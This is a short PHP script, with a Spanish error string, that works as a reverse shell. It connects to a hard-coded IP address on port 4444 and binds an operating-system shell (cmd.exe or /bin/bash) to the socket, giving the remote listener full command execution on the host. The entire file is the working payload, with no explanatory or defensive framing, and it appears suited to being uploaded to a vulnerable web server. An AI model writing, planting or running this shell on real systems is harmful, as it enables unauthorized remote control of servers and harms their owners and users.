<?php
$ip = "192.168.169.31";
$port = 4444;

$sock = fsockopen($ip, $port);
if (!$sock) {
    die("No se pudo conectar");
}

$cmd = (strtoupper(substr(PHP_OS, 0, 3)) === 'WIN') ? 'cmd.exe' : '/bin/bash';
$proc = proc_open($cmd, [
    0 => $sock,
    1 => $sock,
    2 => $sock
], $pipes);

if (is_resource($proc)) {
    proc_close($proc);
}
?>
